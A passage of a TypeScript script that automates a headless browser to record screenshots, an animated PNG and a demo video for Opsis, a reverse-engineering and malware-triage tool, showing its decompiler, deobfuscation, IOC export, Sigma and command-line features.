    if (rf) { await ev(`window.opsis.goAny(${JSON.stringify(rf)}, 'rust')`); await idle(3500); }
    await shot('05-rust', 'Rust decompiler: panics with file:line, &str, match, loops', 'Rollup native module for Windows (Rust, MIT)');
    await ev(`window.opsis.openPath('esbuild')`); await idle(2500);
    await ev(`window.opsis.show('t:go')`); await idle(2000);
    await shot('06-go', 'Go binaries: version, modules, functions by package', 'esbuild (Go, MIT)');
    await ev(`window.opsis.toolsView('triage', 'iocs')`); await idle(1200);
    await shot('07-tools', `${NT} tools, one engine`, 'MCP server for AI · command line · web interface');
    await ev(`window.opsis.openPath('loader.ps1')`); await idle(1200);
    await ev(`window.opsis.toolsView('triage', 'deobfuscate')`); await sleep(600); await clickRun();
    await shot('13-deobfuscate', 'Deobfuscate PowerShell, VBA and batch — nothing runs', 'Layers unwrapped: -EncodedCommand → Deflate stream → final script');
    await ev(`window.opsis.toolsView('triage', 'iocs')`); await sleep(600); await clickRun();
    await shot('14-iocs', 'Indicators of compromise, ready to share', 'URLs, domains, IPs, registry, mutexes, wallets → STIX 2.1 · MISP · Suricata · CSV');
  }

  await term('08-cli-open', 'opsis libtermux.so', () => run(['libtermux.so']), 'One command to start', 'Identity, architecture, protections and the next steps', 34);
  await term('09-cli-call-args', 'opsis call_args libtermux.so __open_2', () => run(['call_args', 'libtermux.so', '__open_2']), 'What does each call receive?', 'call_args reads the arguments at every call site');
  await term('10-cli-cpu-guess', 'opsis cpu_guess dump.bin', () => run(['cpu_guess', 'dump.bin']), 'Raw firmware? Find the CPU', 'cpu_guess: 25 architectures, statistically checked');
  await term('11-cli-mcp', 'claude mcp add opsis -- opsis mcp', `Added stdio MCP server opsis with command: opsis mcp\n\n> Ask your AI: "Open termux.apk, find the native methods and explain createSubprocess"\n\nopsis · open → android view=jni → decompile → call_args\n  · ${NT} tools, ${NC} in the default profile + find_tools / call_tool\n  · every result carries an evidence id (ev_…) the AI can re-read\n  · nothing runs, nothing leaves your machine without permission`, 'Built for AI agents (MCP)', 'Claude Code, Cursor, VS Code, Codex, Windsurf…');
  await term('15-cli-transform', 'opsis transform blob.txt "base64 | xor 0x5a | zlib"', () => run(['transform', 'blob.txt', 'base64 | xor 0x5a | zlib']), 'CyberChef-style decoding chains', 'Base64, XOR, RC4, AES, ChaCha20, 20 decompressors — or just “auto”');
  await term('17-cli-verify-signature', 'opsis verify_signature termux.apk', () => run(['verify_signature', 'termux.apk']), 'Signed — and still intact?', 'Authenticode · Windows catalogs · Apple code signing · APK v1–v3.1 with verity · JAR · kernel modules — verified offline', 30);
  await term('18-cli-sbom', 'opsis sbom rollup.node', () => run(['sbom', 'rollup.node']), 'What is inside? A software bill of materials', 'Rust crates, Go modules, Maven, npm, native libraries, whole systems → CycloneDX 1.5 · SPDX 2.3 · OSV.dev · KEV · EPSS', 28);
  await term('19-cli-explain', 'opsis explain loader.ps1', () => run(['explain', 'loader.ps1']), 'Explained in plain words', 'What it is, who signed it, what it can do, who it talks to — and how much attention it deserves', 30);
  await term('20-cli-syscalls', 'opsis syscalls esbuild', () => run(['syscalls', 'esbuild', '--limit', '18']), 'Direct system calls, named', 'Linux on 9 processors and macOS, from the official kernel tables · ptrace, module loading, fileless execution flagged', 30);
  await term('21-cli-hooks', 'opsis hooks libtermux.so --at Java_com_termux_terminal_JNI_createSubprocess', () => run(['hooks', 'libtermux.so', '--at', 'Java_com_termux_terminal_JNI_createSubprocess']), 'Ready-to-run observation scripts', 'Frida (native and Java), GDB and LLDB: arguments and return value at every call', 30);
  if (IMAGE) await term('22-cli-sbom-system', 'opsis sbom debian-12.1.tar --vulns --limit 3', () => run(['sbom', 'debian-12.1.tar', '--vulns', 'true', '--limit', '3'], { OPSIS_ALLOW_NETWORK: '1' }), 'A whole system, its exploited flaws first', 'Container images, .deb/.rpm/.apk, folders · OSV by distribution · CISA KEV · FIRST EPSS · nothing counted twice', 30);
  await term('23-cli-pcap-tls', 'opsis pcap hellos.pcap --view tls --group', () => run(['pcap', 'hellos.pcap', '--view', 'tls', '--group', 'true']), 'Who is talking? TLS fingerprints', 'JA4 · JA3 · JA3S · QUIC Initial packets decrypted (RFC 9001) — here Edge, curl and Node.js, recorded locally', 30);
  if (OVMF) await term('24-cli-uefi-secure-boot', 'opsis uefi OVMF_VARS.ms.fd', () => run(['uefi', 'OVMF_VARS.ms.fd']), 'Secure Boot keys, read from the firmware', 'EDK2 variable stores · PK, KEK, db, dbx with their certificates and revoked hashes — here Debian\'s OVMF', 30);
  if (PKG) await term('25-cli-macos-pkg', 'opsis package munkitools.pkg', () => run(['package', 'munkitools.pkg']), 'What will this installer do?', 'macOS .pkg: install scripts and what they do, payload, xar checksum and RSA signature verified — here Munki 7.3', 30);
  if (AU3) await term('26-cli-autoit', 'opsis decode WhyNotWin11.exe', () => run(['decode', 'WhyNotWin11.exe']), 'A compiled AutoIt script, decompiled', 'EA05 · EA06 · .a3x: decrypted, decompressed, every token turned back into source; FileInstall files, DLL calls, URLs — here WhyNotWin11', 30);
  if (BUN) await term('27-cli-bun', 'opsis decode opencode.exe', () => run(['decode', 'opencode.exe']), 'What does this executable carry?', 'Bun --compile (1.0 → 1.4), pkg, nexe, Node.js SEA, .NET single-file, AutoIt, Inno Setup, Burn… unpacked and checked — here opencode', 30);
  await term('28-cli-sigma', 'opsis sigma sysmon.xml --file rules --examples 0', () => run(['sigma', 'sysmon.xml', '--file', 'rules', '--examples', '0']), 'Hunt through logs with Sigma rules', 'SigmaHQ rules and pySigma pipelines, offline: EVTX, Sysmon, auditd, CloudTrail, Okta, Zeek, web and proxy logs… — what cannot be evaluated is said', 30);
  await term('29-cli-sigma-alert', 'opsis sigma sysmon.xml --file rules/powershell_encoded.yml --examples 1', () => run(['sigma', 'sysmon.xml', '--file', 'rules/powershell_encoded.yml', '--examples', '1']), 'Every alert with the event behind it', 'The fields the rule reads come first · ATT&CK technique, rule file and record named · windash, base64 and every Sigma modifier evaluated', 30);
  await term('16-cli-signature', 'opsis signature libtermux.so Java_com_termux_terminal_JNI_createSubprocess', () => run(['signature', 'libtermux.so', 'Java_com_termux_terminal_JNI_createSubprocess']), 'Unique byte signatures', 'IDA, x64dbg, C and YARA forms — found again in the next version');

  // ---------- APNG animation (README) ----------
  function crc32(b: Buffer) { let c2 = ~0; for (const x of b) { c2 ^= x; for (let k = 0; k < 8; k++) c2 = (c2 >>> 1) ^ (0xedb88320 & -(c2 & 1)); } return ~c2 >>> 0; }
  const chunk = (t: string, d: Buffer) => { const l = Buffer.alloc(4); l.writeUInt32BE(d.length); const td = Buffer.concat([Buffer.from(t, 'latin1'), d]); const cr = Buffer.alloc(4); cr.writeUInt32BE(crc32(td)); return Buffer.concat([l, td, cr]); };
  const apng = (frames: { rgba: Uint8Array; w: number; h: number }[], delayMs: number): Buffer => {
    const { w, h } = frames[0], parts = [Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])];
    const ih = Buffer.alloc(13); ih.writeUInt32BE(w, 0); ih.writeUInt32BE(h, 4); ih[8] = 8; ih[9] = 6; parts.push(chunk('IHDR', ih));
    const ac = Buffer.alloc(8); ac.writeUInt32BE(frames.length, 0); ac.writeUInt32BE(0, 4); parts.push(chunk('acTL', ac));
    let seq = 0;
    frames.forEach((f, i) => {
      const fc = Buffer.alloc(26); fc.writeUInt32BE(seq++, 0); fc.writeUInt32BE(w, 4); fc.writeUInt32BE(h, 8); fc.writeUInt32BE(0, 12); fc.writeUInt32BE(0, 16); fc.writeUInt16BE(delayMs, 20); fc.writeUInt16BE(1000, 22); fc[24] = 0; fc[25] = 0; parts.push(chunk('fcTL', fc));
      const raw = Buffer.alloc((w * 4 + 1) * h); for (let y = 0; y < h; y++) { raw[y * (w * 4 + 1)] = 0; Buffer.from(f.rgba.buffer, f.rgba.byteOffset + y * w * 4, w * 4).copy(raw, y * (w * 4 + 1) + 1); }
      const z = deflateSync(raw, { level: 9 });
      if (i === 0) parts.push(chunk('IDAT', z)); else { const s = Buffer.alloc(4); s.writeUInt32BE(seq++); parts.push(chunk('fdAT', Buffer.concat([s, z]))); }
    });
    parts.push(chunk('IEND', Buffer.alloc(0)));
    return Buffer.concat(parts);
  };
  if (!only) {
    const pick = ['02-pseudo-c', '01-android', '05-rust', '12-yara-gen', '13-deobfuscate', '19-cli-explain', '03-graph', '23-cli-pcap-tls', '09-cli-call-args', '07-tools'];
    const frames = pick.map((n) => readPng(shots.find((s) => s.name === n)!.small));
    writeFileSync(join(OUT, 'demo.png'), apng(frames, 2600));
    console.log('animation demo.png', frames.length, 'images');
  }
}

// Image shown when the project is shared, drawn from the banner (before the film, whose pointer stays on every later page)
if (!flag('no-stills') && wanted('social-preview')) console.log('social-preview.png', Math.round(await socialPreview(c, join(OUT, 'social-preview.png')) / 1024), 'KiB');

// ---------- Video: a real usage session ----------
if (!flag('no-video') && !only) {
  await viewport(VW, VH);
  await c.send('Page.navigate', { url: url.replace(/#.*$/, '') + '#' + (url.split('#')[1] ?? '') }); await sleep(2500);
  await ev(`(async () => { if (document.documentElement.dataset.theme !== 'dark') window.opsis.theme(); return true; })()`); await sleep(400);
  const icon = existsSync(join(ROOT, 'src', 'ui', 'web', 'icon.svg')) ? 'data:image/svg+xml;base64,' + readFileSync(join(ROOT, 'src', 'ui', 'web', 'icon.svg')).toString('base64') : '';
  // Screen frames: written to disk as they come (display time of each)
  const FR = join(TMP, 'frames'); mkdirSync(FR, { recursive: true });
  const times: { t: number; f: string }[] = [];
  c.on('Page.screencastFrame', (p: any) => { const f = `${String(times.length).padStart(6, '0')}.jpg`; writeFileSync(join(FR, f), Buffer.from(p.data, 'base64')); times.push({ t: p.metadata.timestamp, f }); c.send('Page.screencastFrameAck', { sessionId: p.sessionId }).catch(() => undefined); });
  // Human gestures: curved moves, clicks, irregular typing, shortcuts shown on screen
  let seed = 20261127; const rnd = () => ((seed = (Math.imul(seed, 1103515245) + 12345) >>> 0) >>> 8) / 16777216;
  const H_ = {
    move: async (x: number, y: number) => { const [cx, cy] = await ev('window.__h.at()'); const d = Math.hypot(x - cx, y - cy), ms = Math.round(Math.min(1150, 320 + d * 0.5 + rnd() * 120)); await ev(`window.__h.move(${x}, ${y}, ${ms})`, 10_000); await c.send('Input.dispatchMouseEvent', { type: 'mouseMoved', x, y }); },
    click: async (x: number, y: number, count = 1) => {
      await H_.move(x, y); await sleep(110 + rnd() * 120);
      for (let i = 1; i <= count; i++) { await ev('window.__h.ripple()'); await c.send('Input.dispatchMouseEvent', { type: 'mousePressed', x, y, button: 'left', buttons: 1, clickCount: i }); await sleep(70 + rnd() * 40); await c.send('Input.dispatchMouseEvent', { type: 'mouseReleased', x, y, button: 'left', buttons: 0, clickCount: i }); if (i < count) await sleep(90); }
    },
    find: async (sel: string, text = '', nth = 0) => {
      for (let i = 0; i < 60; i++) { const r = await ev(`window.__h.rect(${JSON.stringify(sel)}, ${JSON.stringify(text)}, ${nth})`); if (r) return r as number[]; await sleep(200); }
      // Diagnostic: screen image and visible elements, to fix the scenario
      writeFileSync(join(OUT, 'video-failure.png'), Buffer.from((await c.send('Page.captureScreenshot', { format: 'png' })).data, 'base64'));
      console.error('view:', await ev(`(() => [...document.querySelectorAll('#view *')].filter((e) => e.children.length === 0 && e.getBoundingClientRect().height > 0).slice(0, 40).map((e) => e.tagName + '.' + e.className + ' ' + (e.textContent || e.placeholder || '').slice(0, 40)).join(' | '))()`));
      throw new Error(`element not found: ${sel} ${text}`);
    },
    tap: async (sel: string, text = '', nth = 0, count = 1) => { const [x, y] = await H_.find(sel, text, nth); await H_.click(Math.round(x), Math.round(y), count); },
    type: async (s: string) => { for (const ch of s) { await c.send('Input.insertText', { text: ch }); await sleep(45 + rnd() * 85 + (ch === ' ' ? 60 : 0)); } },
    key: async (key: string, code: string, vk: number, mods = 0, label = '', commands: string[] = []) => { if (label) await ev(`window.__h.keys(${JSON.stringify(label)})`); await c.send('Input.dispatchKeyEvent', { type: 'rawKeyDown', key, code, windowsVirtualKeyCode: vk, nativeVirtualKeyCode: vk, modifiers: mods, ...(commands.length ? { commands } : {}) }); await sleep(60); await c.send('Input.dispatchKeyEvent', { type: 'keyUp', key, code, windowsVirtualKeyCode: vk, nativeVirtualKeyCode: vk, modifiers: mods }); },
    enter: () => H_.key('Enter', 'Enter', 13),
    selectAll: () => H_.key('a', 'KeyA', 65, 2, '', ['selectAll']),
    wheel: async (x: number, y: number, total: number, steps = 14) => { await H_.move(x, y); for (let i = 0; i < steps; i++) { await c.send('Input.dispatchMouseEvent', { type: 'mouseWheel', x, y, deltaX: 0, deltaY: total / steps }); await sleep(35 + rnd() * 25); } },
    caption: (t: string, s = '') => ev(`window.__h.caption(${JSON.stringify(t)}, ${JSON.stringify(s)})`),
  };
  await c.send('Page.startScreencast', { format: 'jpeg', quality: 88, maxWidth: VW, maxHeight: VH, everyNthFrame: 1 });
  const t0 = Date.now();
  // 1. Title
  await ev(`window.__h.card(${JSON.stringify(icon)}, 'Opsis', 'Reverse engineer anything — natively, with AI', '')`); await sleep(3200);
  await ev('window.__h.uncard()'); await sleep(900);
  // 2. Open an Android application
  await H_.caption('Open any file', 'An Android app here: Termux (open source, GPL-3.0)');
  await H_.tap('#btn-open'); await sleep(900);
  await H_.tap('.files button', 'termux.apk'); await idle(1200);
  await H_.caption('Instant overview', 'Manifest, permissions, components, signatures');
  await H_.wheel(VW / 2, VH / 2, 900, 18); await sleep(1400);
  await H_.wheel(VW / 2, VH / 2, -900, 10); await sleep(500);
  // 3. Native library from the APK: filter, double-click
  await H_.caption('Open the native library straight from the APK', 'Files tab, type to filter, double-click to open');
  await H_.tap('#tabs button', 'Files'); await idle(1000);
  await H_.tap('#view .grid input[type=search]'); await H_.type('x86/libtermux'); await sleep(800);
  await H_.tap('#view .grid .r', 'lib/x86/libtermux.so', 0, 2); await idle(1500);
  // 4. Palette: go to a function
  await H_.caption('Jump anywhere with Ctrl + K', 'Functions, tools, actions');
  await H_.key('k', 'KeyK', 75, 2, 'Ctrl + K'); await sleep(500);
  await H_.type('createSubprocess'); await sleep(600); await H_.enter(); await idle(2200);
  await H_.caption('Readable C with exact JNI types', 'Recovered from the app\u2019s own bytecode · Ghidra decompiler built in');
  await H_.wheel(VW / 2 + 100, VH / 2, 700, 16); await sleep(1800);
  // 5. Graph then strings
  await H_.caption('Control-flow graph', 'Every function, every path');
  await H_.tap('#tabs button', 'Graph'); await idle(1800); await sleep(1200);
  await H_.caption('Strings and the code that uses them', 'URLs, paths, keys, formats — classified');
  await H_.tap('#tabs button', 'Strings'); await idle(1500); await sleep(1200);
  // 6. Generate a YARA rule from the tools page
  await H_.caption(`${NT} tools, a click away`, 'The same tools for you, your scripts and your AI');
  await H_.tap('#btn-tools'); await sleep(900);
  await H_.tap('.tools input[type=search]'); await H_.type('yara'); await sleep(700);
  await H_.tap('.tools button', 'yara_gen'); await sleep(900);
  await H_.caption('Generate a YARA rule', 'Compiled and checked by YARA-X · false positives removed against clean files');
  await H_.tap('button.primary', 'Run'); await idle(1500);
  await H_.wheel(VW * 0.62, VH / 2, 500, 12); await sleep(1800);
  // 7. Deobfuscate a PowerShell script, then its indicators
  await H_.caption('Obfuscated PowerShell?', 'Open it — nothing is executed');
  await H_.tap('#btn-open'); await sleep(900);
  await H_.tap('.files button', 'loader.ps1'); await idle(1200);
  await H_.tap('#btn-tools'); await sleep(700);
  await H_.tap('.tools input[type=search]'); await H_.selectAll(); await H_.type('deobf'); await sleep(600);
  await H_.tap('.tools button', 'deobfuscate'); await sleep(800);
  await H_.tap('button.primary', 'Run'); await idle(1500);
  await H_.caption('Every layer unwrapped', '-EncodedCommand → Deflate stream → the real script, with its URLs');
  await H_.wheel(VW * 0.62, VH / 2, 650, 14); await sleep(2200);
  await H_.tap('.tools input[type=search]'); await H_.selectAll(); await H_.type('iocs'); await sleep(600);
  await H_.tap('.tools button', 'iocs'); await sleep(800);
  await H_.tap('button.primary', 'Run'); await idle(1500);
  await H_.caption('Indicators of compromise', 'Export to STIX 2.1, MISP, Suricata rules or CSV');
  await sleep(2600);
  // 7 bis. The plain-language explanation, for non-specialists
  await H_.tap('.tools input[type=search]'); await H_.selectAll(); await H_.type('explain'); await sleep(600);
  await H_.tap('.tools button', 'explain'); await sleep(800);
  await H_.tap('button.primary', 'Run'); await idle(2500);
  await H_.caption('Explained in plain words', 'For anyone, not only specialists — what it does, and how much attention it deserves');
  await H_.wheel(VW * 0.62, VH / 2, 450, 12); await sleep(2800);
  // 8. Rust
  await H_.caption('');
  await H_.tap('#btn-open'); await sleep(900);
  await H_.tap('.files button', 'rollup.node'); await idle(2500);
  await H_.caption('Rust, decompiled and verified', 'Rollup\u2019s native module (Rust, MIT)');
  const rf = await ev(`(async () => { const r = await window.opsis.call('rust_functions', { target: window.opsis.state.cur, origin: 'project', limit: 2000 }); const l = Array.isArray(r?.data) ? r.data : (r?.data?.functions ?? []); const ok = l.filter((x) => Number(x.size) >= 180 && Number(x.size) <= 700); ok.sort((a, b) => Number(b.size) - Number(a.size)); const row = ok[0] ?? l[0]; return row ? [String(row.path ?? row.name ?? ''), String(row.address)] : null; })()`);
  if (rf) {
    const [nm, addr] = rf as string[], part = nm.split('::').filter(Boolean).slice(-2).join('::').slice(0, 40) || addr;
    await H_.key('k', 'KeyK', 75, 2, 'Ctrl + K'); await sleep(500); await H_.type(part); await sleep(800);
    // Name not found in the palette (different display): the address is typed, as a human would.
    if (!(await ev(`document.querySelectorAll('dialog .vlist .r').length`))) { await H_.selectAll(); await H_.type(addr); await sleep(800); }
    await H_.enter(); await idle(1800);
    await H_.tap('#tabs button', 'Rust'); await idle(3000);
    await H_.wheel(VW / 2 + 100, VH / 2, 500, 12); await sleep(2200);
  }
  // 9. Terminal: the commands typed as by a human
  await H_.caption('');
  await c.send('Page.navigate', { url: 'data:text/html;base64,' + Buffer.from(termHtml('Terminal — opsis')).toString('base64') }); await sleep(900);
  const typeCmd = async (cmd: string, out: string, max = 26) => {
    await ev(`(() => { const o = document.getElementById('o'); o.insertAdjacentHTML('beforeend', '<span class="p">$</span> <span class="c" id="cmd"></span><span class="k" id="kk"></span>'); return true; })()`);
    for (const ch of cmd) { await on("(s) => { document.getElementById('cmd').textContent += s; }", ch); await sleep(38 + rnd() * 70); }
    await sleep(500);
    const lines = out.replace(/\nevidence ev_\w+.*$/m, '').trimEnd().split('\n').slice(0, max);
    await ev(`(() => { document.getElementById('kk').remove(); document.getElementById('cmd').removeAttribute('id'); return true; })()`);
    for (const l of lines) { await on("(s) => { document.getElementById('o').insertAdjacentText('beforeend', s); }", `\n${l}`); await sleep(55); }
    await ev(`(() => { document.getElementById('o').insertAdjacentText('beforeend', '\\n\\n'); return true; })()`);
  };
  await H_.caption('Same engine on the command line', 'Every tool, every parameter, --json for scripts');
  await typeCmd('opsis transform blob.txt "base64 | xor 0x5a | zlib"', run(['transform', 'blob.txt', 'base64 | xor 0x5a | zlib']), 12);
  await sleep(1800);
  await ev(`(() => { document.getElementById('o').textContent = ''; return true; })()`);
  await H_.caption('Signed — and still intact?', 'Authenticode, Apple, APK v1–v3.1, JAR · SBOM in CycloneDX and SPDX · ATT&CK');
  await typeCmd('opsis verify_signature termux.apk', run(['verify_signature', 'termux.apk']), 18);
  await sleep(2400);
  await ev(`(() => { document.getElementById('o').textContent = ''; return true; })()`);
  if (IMAGE) {
    await H_.caption('A whole system, its exploited flaws first', 'Debian 12.1 image · OSV by distribution · CISA KEV · FIRST EPSS · nothing counted twice');
    await typeCmd('opsis sbom debian-12.1.tar --vulns --limit 2', run(['sbom', 'debian-12.1.tar', '--vulns', 'true', '--limit', '2'], { OPSIS_ALLOW_NETWORK: '1' }), 24);
    await sleep(3200);
    await ev(`(() => { document.getElementById('o').textContent = ''; return true; })()`);
  }
  await H_.caption('Who is talking? TLS fingerprints', 'JA4 · JA3 · JA3S · QUIC decrypted — Edge, curl and Node.js recorded locally');
  await typeCmd('opsis pcap hellos.pcap --view tls --group', run(['pcap', 'hellos.pcap', '--view', 'tls', '--group', 'true']), 24);
  await sleep(2800);
  await ev(`(() => { document.getElementById('o').textContent = ''; return true; })()`);
  if (OVMF) {
    await H_.caption('Secure Boot keys, straight from the firmware', 'UEFI variable store of Debian\u2019s OVMF · PK, KEK, db, dbx with their certificates');
    await typeCmd('opsis uefi OVMF_VARS.ms.fd', run(['uefi', 'OVMF_VARS.ms.fd']), 26);
    await sleep(3000);
    await ev(`(() => { document.getElementById('o').textContent = ''; return true; })()`);
  }
  if (PKG) {
    await H_.caption('What will this installer do?', 'macOS package: install scripts and what they do, payload, signature verified');
    await typeCmd('opsis package munkitools.pkg', run(['package', 'munkitools.pkg']), 26);
    await sleep(3000);
    await ev(`(() => { document.getElementById('o').textContent = ''; return true; })()`);
  }
  await H_.caption('And for your AI agents (MCP)', 'Claude Code, Cursor, VS Code, Codex, Windsurf…');
  await typeCmd('claude mcp add opsis -- opsis mcp', `Added stdio MCP server opsis with command: opsis mcp\n\n  · ${NT} tools, ${NC} in the default profile + find_tools / call_tool\n  · every result carries an evidence id (ev_…) the AI can re-read\n  · nothing runs, nothing leaves your machine without permission`, 10);
  await sleep(2600);
  await H_.caption('');
  // 10. End
  await ev(`window.__h.card(${JSON.stringify(icon)}, 'Opsis', 'Open source · MIT · no Java, no Python', 'github.com/isneoz1/opsis')`); await sleep(4200);
  await c.send('Page.stopScreencast');
  await sleep(500);
  console.log('session recorded', Math.round((Date.now() - t0) / 1000), 's,', times.length, 'images');

  // Encoding: the frames replayed at their time on a canvas recorded by MediaRecorder (H.264 if possible)
  const list = times.map((q) => ({ t: q.t - times[0].t, f: q.f }));
  let done: (v: { type: string; size: number }) => void;
  const finished = new Promise<{ type: string; size: number }>((r) => (done = r));
  function recorder(W2: number, H2: number) {
    (async () => {
      const list = await (await fetch('/frames.json')).json();
      const cv = document.createElement('canvas'); cv.width = W2; cv.height = H2; document.body.append(cv);
      const g = cv.getContext('2d') as CanvasRenderingContext2D;
      const types = ['video/mp4;codecs=avc1.640028', 'video/mp4;codecs=avc1', 'video/mp4', 'video/webm;codecs=vp9', 'video/webm'], type = types.find((t) => MediaRecorder.isTypeSupported(t)) ?? '';
      const rec = new MediaRecorder(cv.captureStream(30), { mimeType: type, videoBitsPerSecond: 4_500_000 }), parts: Blob[] = [];
      rec.ondataavailable = (e) => { if (e.data.size) parts.push(e.data); };
      // Decoding ahead (at most 40 frames in advance); display driven by requestAnimationFrame, the only moment when a
      // headless browser produces the frames of the canvas stream.
      const ready: (ImageBitmap | null)[] = new Array(list.length).fill(null);
      let i = 0;
      (async () => { for (let k = 0; k < list.length; k++) { while (k > i + 40) await new Promise((r) => setTimeout(r, 15)); ready[k] = await createImageBitmap(await (await fetch('/f/' + list[k].f)).blob()); } })();
      while (!ready[0]) await new Promise((r) => setTimeout(r, 20));
      g.drawImage(ready[0], 0, 0, W2, H2);
      rec.start(1000);
      const start = performance.now(), last = list[list.length - 1].t * 1000;
      let shown: ImageBitmap | null = null, drawn = 0;
      await new Promise<void>((done) => {
        const tick = () => {
          const el = performance.now() - start;
          let next: ImageBitmap | null = null;
          while (i < list.length && ready[i] && list[i].t * 1000 <= el) { if (next) next.close(); next = ready[i]; ready[i] = null; i++; }
          if (next) { g.drawImage(next, 0, 0, W2, H2); if (shown) shown.close(); shown = next; drawn = el; }
          // Still screen: the current frame is redrawn so that the stream does not stop (end included)
          else if (shown && el - drawn > 30) { g.drawImage(shown, 0, 0, W2, H2); drawn = el; }
          if (i >= list.length && el > last + 4000) done(); else requestAnimationFrame(tick);
        };
        requestAnimationFrame(tick);
      });
      rec.stop(); await new Promise((r) => (rec.onstop = r));
      const blob = new Blob(parts, { type });
      await fetch('/video?type=' + encodeURIComponent(type), { method: 'POST', body: blob });
    })();
  }
  const srv = createServer((req, res) => {
    const u = new URL(req.url ?? '/', 'http://x');
    if (u.pathname === '/') { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }); res.end(`<!doctype html><body style="margin:0;background:#000"><script>(${recorder.toString()})(${VW}, ${VH})</script>`); return; }
    if (u.pathname === '/frames.json') { res.writeHead(200, { 'content-type': 'application/json' }); res.end(JSON.stringify(list)); return; }
    if (u.pathname.startsWith('/f/')) { const f = join(FR, basename(u.pathname)); if (!existsSync(f)) { res.writeHead(404); res.end(); return; } res.writeHead(200, { 'content-type': 'image/jpeg' }); res.end(readFileSync(f)); return; }
    if (u.pathname === '/video' && req.method === 'POST') {
      const chunks: Buffer[] = []; req.on('data', (d) => chunks.push(d)); req.on('end', () => {
        let b = Buffer.concat(chunks);
        const type = u.searchParams.get('type') ?? '', ext = type.startsWith('video/mp4') ? 'mp4' : 'webm';
        // Fragmented MP4 from MediaRecorder → classic MP4: exact duration and free seeking in all players
        if (ext === 'mp4') { const r = defragment(b); b = r.mp4; console.log('MP4 reordered:', r.samples, 'images,', r.seconds.toFixed(1), 's'); }
        writeFileSync(join(OUT, `opsis-demo.${ext}`), b); res.writeHead(200); res.end('ok'); done({ type, size: b.length });
      });
      return;
    }
    res.writeHead(404); res.end();
  });
  await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
  const vport = (srv.address() as any).port;
  await c.send('Page.navigate', { url: `http://127.0.0.1:${vport}/` });
  const v = await Promise.race([finished, sleep(600_000).then(() => { throw new Error('encoding too long'); })]) as { type: string; size: number };
  console.log('opsis-demo video', v.type, Math.round(v.size / 1024), 'KiB,', Math.round(list[list.length - 1].t), 's');
  srv.close();
}

await c.send('Browser.close').catch(() => undefined);
c.close(); br.kill(); ui.kill();
if (process.env.OPSIS_MEDIA_KEEP) console.log('working folder kept:', TMP);
else { try { rmSync(TMP, { recursive: true, force: true }); } catch { /* files still open */ } }
process.exit(0);
